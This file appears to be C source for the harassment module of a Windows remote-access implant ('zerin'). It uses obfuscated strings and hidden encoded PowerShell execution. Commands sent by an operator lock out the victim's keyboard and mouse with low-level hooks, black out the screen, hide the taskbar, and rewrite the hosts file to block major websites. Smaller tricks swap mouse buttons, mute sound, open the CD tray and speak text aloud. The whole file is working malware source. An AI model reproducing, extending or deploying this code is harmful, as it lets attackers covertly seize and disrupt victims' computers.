#include "zerin.h"
#include "obf_strings_gen.h"
#include <stdlib.h>
#include <string.h>
#include <stdio.h>
#include <shellapi.h>

/* helper: run a powershell one-liner hidden, capture output.
 * Uses -EncodedCommand with base64(UTF-16LE) to avoid shell injection
 * via double-quote escaping in the script string. */
static int run_ps(const char *script, task_result_t *result) {
    /* Convert UTF-8 script to UTF-16LE for -EncodedCommand */
    size_t slen = strlen(script);
    int wlen = MultiByteToWideChar(CP_UTF8, 0, script, (int)slen, NULL, 0);
    if (wlen <= 0) { result->error_code = -1; return -1; }

    wchar_t *wscript = (wchar_t *)malloc((size_t)wlen * sizeof(wchar_t));
    if (!wscript) { result->error_code = -1; return -1; }
    MultiByteToWideChar(CP_UTF8, 0, script, (int)slen, wscript, wlen);

    /* Base64-encode the UTF-16LE bytes */
    extern char *base64_encode(const uint8_t *data, size_t len, size_t *out_len);
    size_t b64_len = 0;
    char *b64 = base64_encode((const uint8_t *)wscript, (size_t)wlen * sizeof(wchar_t), &b64_len);
    free(wscript);
    if (!b64) { result->error_code = -1; return -1; }

    /* Build: powershell -NoProfile -WindowStyle Hidden -EncodedCommand <base64> */
    char ps_fmt[128];
    obf_decrypt_to(OBF_PS_ENCODED_HIDDEN, ps_fmt, sizeof(ps_fmt));
    size_t clen = strlen(ps_fmt) + b64_len + 1;
    char *cmd = (char *)malloc(clen);
    if (!cmd) { obf_wipe(ps_fmt, sizeof(ps_fmt)); free(b64); result->error_code = -1; return -1; }

    snprintf(cmd, clen, ps_fmt, b64);
    obf_wipe(ps_fmt, sizeof(ps_fmt));
    free(b64);

    STARTUPINFOA si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si);

    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE rd = NULL, wr = NULL;
    CreatePipe(&rd, &wr, &sa, 0);
    SetHandleInformation(rd, HANDLE_FLAG_INHERIT, 0);
    si.dwFlags    = STARTF_USESTDHANDLES;
    si.hStdOutput = wr;
    si.hStdError  = wr;
    si.hStdInput  = NULL;

    BOOL ok = CreateProcessA(NULL, cmd, NULL, NULL, TRUE,
                             CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    free(cmd);
    CloseHandle(wr);

    if (!ok) {
        CloseHandle(rd);
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("ERR 401: process create");
        return -1;
    }

    WaitForSingleObject(pi.hProcess, 15000);

    char buf[4096];
    DWORD n = 0;
    ReadFile(rd, buf, sizeof(buf) - 1, &n, NULL);
    buf[n] = '\0';
    CloseHandle(rd);

    DWORD ec = 0;
    GetExitCodeProcess(pi.hProcess, &ec);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    result->success = (ec == 0);
    result->output  = _strdup(buf);
    result->error_code = (int32_t)ec;
    return 0;
}

/* ── troll_msgbox ────────────────────────────────────────────────────
 * Show a Win32 message box on the target desktop.
 * args[0]: message text
 * args[1] (optional): title (default "Alert")
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_msgbox(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    const char *msg   = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "Hello!";
    const char *title = (task->num_args >= 2 && task->args[1]) ? task->args[1] : "Alert";

    /* Run on a thread so we don't block the beacon loop */
    MessageBoxA(NULL, msg, title, MB_OK | MB_ICONINFORMATION | MB_SETFOREGROUND);

    result->success = true;
    result->output  = _strdup("Message box displayed");
    return 0;
}

/* ── troll_tts ───────────────────────────────────────────────────────
 * Speak text aloud using Windows SAPI.
 * args[0]: text to speak
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_tts(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 1 || !task->args[0]) {
        result->success = false;
        result->error_code = 1;
        result->error_message = _strdup("No text specified");
        return -1;
    }

    /* Escape single quotes in the text */
    const char *text = task->args[0];
    size_t len = strlen(text);
    char *escaped = (char *)malloc(len * 2 + 1);
    if (!escaped) { result->error_code = -1; return -1; }

    size_t j = 0;
    for (size_t i = 0; i < len; i++) {
        if (text[i] == '\'') { escaped[j++] = '\''; escaped[j++] = '\''; }
        else escaped[j++] = text[i];
    }
    escaped[j] = '\0';

    char script[2048];
    snprintf(script, sizeof(script),
             "(New-Object -ComObject SAPI.SpVoice).Speak('%s')", escaped);
    free(escaped);

    return run_ps(script, result);
}

/* ── troll_website ───────────────────────────────────────────────────
 * Open a URL in the default browser.
 * args[0]: URL
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_website(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    if (task->num_args < 1 || !task->args[0]) {
        result->success = false;
        result->error_code = 1;
        result->error_message = _strdup("No URL specified");
        return -1;
    }

    HINSTANCE r = ShellExecuteA(NULL, "open", task->args[0], NULL, NULL, SW_SHOWNORMAL);
    if ((intptr_t)r <= 32) {
        result->success = false;
        result->error_code = (int32_t)(intptr_t)r;
        result->error_message = _strdup("Failed to open URL");
        return -1;
    }

    result->success = true;
    result->output  = _strdup("URL opened in browser");
    return 0;
}

/* ── troll_wallpaper ─────────────────────────────────────────────────
 * Change the desktop wallpaper.
 * args[0]: "black" | "white" | file path
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_wallpaper(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    const char *arg = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "black";

    if (strcmp(arg, "black") == 0 || strcmp(arg, "white") == 0) {
        /* Set a solid color by clearing wallpaper and changing bg color */
        SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, (void *)"", SPIF_UPDATEINIFILE);

        int color = (strcmp(arg, "black") == 0) ? 0 : 0x00FFFFFF;
        int elements[] = { COLOR_DESKTOP };
        DWORD colors[] = { (DWORD)color };
        SetSysColors(1, elements, colors);

        result->success = true;
        char msg[64];
        snprintf(msg, sizeof(msg), "Wallpaper set to %s", arg);
        result->output = _strdup(msg);
        return 0;
    }

    /* Treat as file path */
    BOOL ok = SystemParametersInfoA(SPI_SETDESKWALLPAPER, 0, (void *)arg,
                                     SPIF_UPDATEINIFILE | SPIF_SENDCHANGE);
    if (!ok) {
        result->success = false;
        result->error_code = (int32_t)GetLastError();
        result->error_message = _strdup("Failed to set wallpaper");
        return -1;
    }

    result->success = true;
    result->output  = _strdup("Wallpaper changed");
    return 0;
}

/* ── troll_taskbar ───────────────────────────────────────────────────
 * Hide or show the Windows taskbar.
 * args[0]: "hide" | "show"
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_taskbar(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;

    const char *action = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "hide";
    HWND taskbar = FindWindowA("Shell_TrayWnd", NULL);

    if (!taskbar) {
        result->success = false;
        result->error_message = _strdup("Taskbar window not found");
        return -1;
    }

    /* Also grab the secondary taskbar (Windows 11) and Start button */
    HWND secondary = FindWindowA("Shell_SecondaryTrayWnd", NULL);
    HWND startBtn  = FindWindowA("Button", "Start");

    if (strcmp(action, "hide") == 0) {
        ShowWindow(taskbar, SW_HIDE);
        if (secondary) ShowWindow(secondary, SW_HIDE);
        if (startBtn)  ShowWindow(startBtn, SW_HIDE);
        result->output = _strdup("Taskbar hidden");
    } else {
        ShowWindow(taskbar, SW_SHOW);
        SetWindowPos(taskbar, HWND_TOPMOST, 0, 0, 0, 0,
                     SWP_NOMOVE | SWP_NOSIZE | SWP_SHOWWINDOW);
        SetWindowPos(taskbar, HWND_NOTOPMOST, 0, 0, 0, 0,
                     SWP_NOMOVE | SWP_NOSIZE | SWP_SHOWWINDOW);
        if (secondary) {
            ShowWindow(secondary, SW_SHOW);
            SetWindowPos(secondary, HWND_TOPMOST, 0, 0, 0, 0,
                         SWP_NOMOVE | SWP_NOSIZE | SWP_SHOWWINDOW);
            SetWindowPos(secondary, HWND_NOTOPMOST, 0, 0, 0, 0,
                         SWP_NOMOVE | SWP_NOSIZE | SWP_SHOWWINDOW);
        }
        if (startBtn) ShowWindow(startBtn, SW_SHOW);
        result->output = _strdup("Taskbar shown");
    }

    result->success = true;
    return 0;
}

/* ── troll_cd_tray ───────────────────────────────────────────────────
 * Open the CD/DVD drive tray.
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_cd_tray(const task_t *task, task_result_t *result, char *cwd) {
    (void)task; (void)cwd;

    /* mciSendStringA is in winmm.dll — load dynamically */
    typedef DWORD (WINAPI *mciSendStringA_fn)(LPCSTR, LPSTR, UINT, HANDLE);
    HMODULE hm = LoadLibraryA("winmm.dll");
    if (!hm) {
        result->success = false;
        result->error_message = _strdup("Failed to load winmm.dll");
        return -1;
    }

    mciSendStringA_fn pMci = (mciSendStringA_fn)GetProcAddress(hm, "mciSendStringA");
    if (!pMci) {
        FreeLibrary(hm);
        result->success = false;
        result->error_message = _strdup("mciSendStringA not found");
        return -1;
    }

    pMci("set cdaudio door open", NULL, 0, NULL);
    FreeLibrary(hm);

    result->success = true;
    result->output  = _strdup("CD tray opened");
    return 0;
}

/* ── troll_swapmouse ────────────────────────────────────────────────
 * Toggle swap of left/right mouse buttons.
 * args[0]: "on" | "off"  (on = swapped)
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_swapmouse(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;
    const char *action = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "on";
    BOOL swap = (strcmp(action, "off") != 0);
    SwapMouseButton(swap);
    result->success = true;
    result->output = _strdup(swap ? "Mouse buttons swapped" : "Mouse buttons restored");
    return 0;
}

/* ── troll_disablesound ─────────────────────────────────────────────
 * Mute or unmute system master volume via PowerShell + AudioDeviceCmdlets
 * or the simple SendMessage approach to the system tray.
 * args[0]: "on" | "off"  (on = muted)
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_disablesound(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;
    const char *action = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "on";
    int mute = (strcmp(action, "off") != 0);

    char script[256];
    if (mute) {
        snprintf(script, sizeof(script),
            "$obj = New-Object -ComObject WScript.Shell; $obj.SendKeys([char]173)");
    } else {
        snprintf(script, sizeof(script),
            "$obj = New-Object -ComObject WScript.Shell; $obj.SendKeys([char]173)");
    }
    /* VK_VOLUME_MUTE = 0xAD = 173 — toggles mute on/off */
    return run_ps(script, result);
}

/* ── troll_blackscreen ──────────────────────────────────────────────
 * Cover the screen with a topmost black window, or remove it.
 * args[0]: "on" | "off"
 * ─────────────────────────────────────────────────────────────────── */
static HWND g_black_hwnd = NULL;

static LRESULT CALLBACK BlackWndProc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hwnd, &ps);
            RECT rc;
            GetClientRect(hwnd, &rc);
            FillRect(hdc, &rc, (HBRUSH)GetStockObject(BLACK_BRUSH));
            EndPaint(hwnd, &ps);
            return 0;
        }
        case WM_ERASEBKGND:
            return 1;
        case WM_CLOSE:
            DestroyWindow(hwnd);
            return 0;
        case WM_DESTROY:
            PostQuitMessage(0);
            return 0;
        default:
            return DefWindowProcA(hwnd, msg, wp, lp);
    }
}

static DWORD WINAPI BlackScreenThread(LPVOID param) {
    (void)param;
    char blk_cls[32];
    obf_decrypt_to(OBF_BLACK_CLASS, blk_cls, sizeof(blk_cls));
    WNDCLASSA wc = {0};
    wc.lpfnWndProc   = BlackWndProc;
    wc.hInstance      = GetModuleHandleA(NULL);
    wc.lpszClassName  = blk_cls;
    wc.hbrBackground  = (HBRUSH)GetStockObject(BLACK_BRUSH);
    RegisterClassA(&wc);

    int cx = GetSystemMetrics(SM_CXSCREEN);
    int cy = GetSystemMetrics(SM_CYSCREEN);

    HWND hwnd = CreateWindowExA(
        WS_EX_TOPMOST | WS_EX_TOOLWINDOW,
        blk_cls, "",
        WS_POPUP | WS_VISIBLE,
        0, 0, cx, cy,
        NULL, NULL, wc.hInstance, NULL);

    if (!hwnd) return 1;
    g_black_hwnd = hwnd;

    SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, cx, cy,
                 SWP_SHOWWINDOW | SWP_NOMOVE | SWP_NOSIZE);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return 0;
}

int cmd_troll_blackscreen(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;
    const char *action = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "on";

    if (strcmp(action, "off") == 0) {
        if (g_black_hwnd) {
            /* Post WM_CLOSE to the window's own thread instead of calling
             * DestroyWindow from this thread (which is not the owner).
             * DestroyWindow from a different thread is undefined behavior. */
            PostMessage(g_black_hwnd, WM_CLOSE, 0, 0);
            g_black_hwnd = NULL;
        }
        result->success = true;
        result->output = _strdup("Black screen removed");
    } else {
        if (g_black_hwnd) {
            result->success = true;
            result->output = _strdup("Black screen already active");
            return 0;
        }
        HANDLE ht = CreateThread(NULL, 0, BlackScreenThread, NULL, 0, NULL);
        if (ht) CloseHandle(ht);
        result->success = true;
        result->output = _strdup("Black screen activated");
    }
    return 0;
}

/* ── Low-level hook infrastructure for keyboard/mouse blocking ───── */
static HHOOK  g_kb_hook    = NULL;
static HANDLE g_kb_thread  = NULL;
static DWORD  g_kb_tid     = 0;

static HHOOK  g_mouse_hook   = NULL;
static HANDLE g_mouse_thread = NULL;
static DWORD  g_mouse_tid    = 0;

static LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) return 1; /* block all keyboard input */
    return CallNextHookEx(g_kb_hook, nCode, wParam, lParam);
}

static DWORD WINAPI KeyboardBlockThread(LPVOID param) {
    (void)param;
    g_kb_hook = SetWindowsHookExA(WH_KEYBOARD_LL, LowLevelKeyboardProc, GetModuleHandleA(NULL), 0);
    if (!g_kb_hook) return 1;
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    UnhookWindowsHookEx(g_kb_hook);
    g_kb_hook = NULL;
    return 0;
}

static LRESULT CALLBACK LowLevelMouseProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) return 1; /* block all mouse input */
    return CallNextHookEx(g_mouse_hook, nCode, wParam, lParam);
}

static DWORD WINAPI MouseBlockThread(LPVOID param) {
    (void)param;
    g_mouse_hook = SetWindowsHookExA(WH_MOUSE_LL, LowLevelMouseProc, GetModuleHandleA(NULL), 0);
    if (!g_mouse_hook) return 1;
    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    UnhookWindowsHookEx(g_mouse_hook);
    g_mouse_hook = NULL;
    return 0;
}

/* ── troll_disablekeyboard ──────────────────────────────────────────
 * Block/unblock keyboard input using a low-level keyboard hook.
 * args[0]: "on" | "off"  (on = disabled)
 * No elevation required — works from any process.
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_disablekeyboard(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;
    const char *action = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "on";

    if (strcmp(action, "off") == 0) {
        if (g_kb_thread && g_kb_tid) {
            PostThreadMessage(g_kb_tid, WM_QUIT, 0, 0);
            WaitForSingleObject(g_kb_thread, 3000);
            CloseHandle(g_kb_thread);
            g_kb_thread = NULL;
            g_kb_tid = 0;
        }
        result->success = true;
        result->output = _strdup("Keyboard enabled");
    } else {
        if (g_kb_thread) {
            result->success = true;
            result->output = _strdup("Keyboard already disabled");
            return 0;
        }
        g_kb_thread = CreateThread(NULL, 0, KeyboardBlockThread, NULL, 0, &g_kb_tid);
        if (!g_kb_thread) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to create keyboard hook thread");
            return -1;
        }
        /* Give the hook thread time to install */
        Sleep(100);
        result->success = true;
        result->output = _strdup("Keyboard disabled");
    }
    return 0;
}

/* ── troll_disablemouse ─────────────────────────────────────────────
 * Block/unblock all mouse input using a low-level mouse hook.
 * args[0]: "on" | "off"  (on = disabled)
 * No elevation required — works from any process.
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_disablemouse(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;
    const char *action = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "on";

    if (strcmp(action, "off") == 0) {
        if (g_mouse_thread && g_mouse_tid) {
            PostThreadMessage(g_mouse_tid, WM_QUIT, 0, 0);
            WaitForSingleObject(g_mouse_thread, 3000);
            CloseHandle(g_mouse_thread);
            g_mouse_thread = NULL;
            g_mouse_tid = 0;
        }
        /* Restore cursor visibility just in case */
        ClipCursor(NULL);
        while (ShowCursor(TRUE) < 0) {}
        result->success = true;
        result->output = _strdup("Mouse enabled");
    } else {
        if (g_mouse_thread) {
            result->success = true;
            result->output = _strdup("Mouse already disabled");
            return 0;
        }
        g_mouse_thread = CreateThread(NULL, 0, MouseBlockThread, NULL, 0, &g_mouse_tid);
        if (!g_mouse_thread) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Failed to create mouse hook thread");
            return -1;
        }
        Sleep(100);
        result->success = true;
        result->output = _strdup("Mouse disabled");
    }
    return 0;
}

/* ── troll_reroutesites ─────────────────────────────────────────────
 * Add/remove entries in the Windows hosts file to redirect all traffic
 * to 127.0.0.1.  Uses a set of common domains.
 * args[0]: "on" | "off"
 * ─────────────────────────────────────────────────────────────────── */
int cmd_troll_reroutesites(const task_t *task, task_result_t *result, char *cwd) {
    (void)cwd;
    const char *action = (task->num_args >= 1 && task->args[0]) ? task->args[0] : "on";

    /* Domains to redirect */
    static const char *domains[] = {
        "google.com", "www.google.com",
        "facebook.com", "www.facebook.com",
        "youtube.com", "www.youtube.com",
        "twitter.com", "www.twitter.com", "x.com", "www.x.com",
        "instagram.com", "www.instagram.com",
        "reddit.com", "www.reddit.com",
        "tiktok.com", "www.tiktok.com",
        "amazon.com", "www.amazon.com",
        "wikipedia.org", "www.wikipedia.org",
        "netflix.com", "www.netflix.com",
        "twitch.tv", "www.twitch.tv",
        "discord.com", "www.discord.com",
        "github.com", "www.github.com",
        "stackoverflow.com", "www.stackoverflow.com",
        "microsoft.com", "www.microsoft.com",
        NULL
    };

    char hosts_path_buf[64];
    obf_decrypt_to(OBF_HOSTS_PATH, hosts_path_buf, sizeof(hosts_path_buf));
    const char *hosts_path = hosts_path_buf;
    const char *marker = "# ZERIN_REROUTE";

    if (strcmp(action, "off") == 0) {
        /* Read hosts, remove lines with our marker */
        FILE *fp = fopen(hosts_path, "r");
        if (!fp) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Cannot read hosts file (need admin)");
            return -1;
        }

        char *buf = (char *)calloc(1, 65536);
        size_t pos = 0;
        char line[512];
        while (fgets(line, sizeof(line), fp)) {
            if (!strstr(line, marker)) {
                size_t ll = strlen(line);
                if (pos + ll >= 65536 - 1) {
                    break; /* buffer full, stop to prevent overflow */
                }
                memcpy(buf + pos, line, ll);
                pos += ll;
            }
        }
        fclose(fp);

        fp = fopen(hosts_path, "w");
        if (!fp) {
            free(buf);
            result->success = false;
            result->error_message = _strdup("Cannot write hosts file (need admin)");
            return -1;
        }
        fwrite(buf, 1, pos, fp);
        fclose(fp);
        free(buf);

        /* Flush DNS */
        char cmd[64];
        obf_decrypt_to(OBF_IPCONFIG_FLUSH, cmd, sizeof(cmd));
        STARTUPINFOA si = {0};
        PROCESS_INFORMATION pi = {0};
        si.cb = sizeof(si);
        if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, 5000);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }

        result->success = true;
        result->output = _strdup("Host redirects removed");
    } else {
        /* Append redirect entries */
        FILE *fp = fopen(hosts_path, "a");
        if (!fp) {
            result->success = false;
            result->error_code = (int32_t)GetLastError();
            result->error_message = _strdup("Cannot write hosts file (need admin)");
            return -1;
        }

        fprintf(fp, "\n");
        for (int i = 0; domains[i]; i++) {
            fprintf(fp, "127.0.0.1 %s %s\n", domains[i], marker);
        }
        fclose(fp);

        /* Flush DNS */
        char cmd[64];
        obf_decrypt_to(OBF_IPCONFIG_FLUSH, cmd, sizeof(cmd));
        STARTUPINFOA si = {0};
        PROCESS_INFORMATION pi = {0};
        si.cb = sizeof(si);
        if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
            WaitForSingleObject(pi.hProcess, 5000);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }

        result->success = true;
        result->output = _strdup("Sites rerouted to localhost");
    }
    return 0;
}
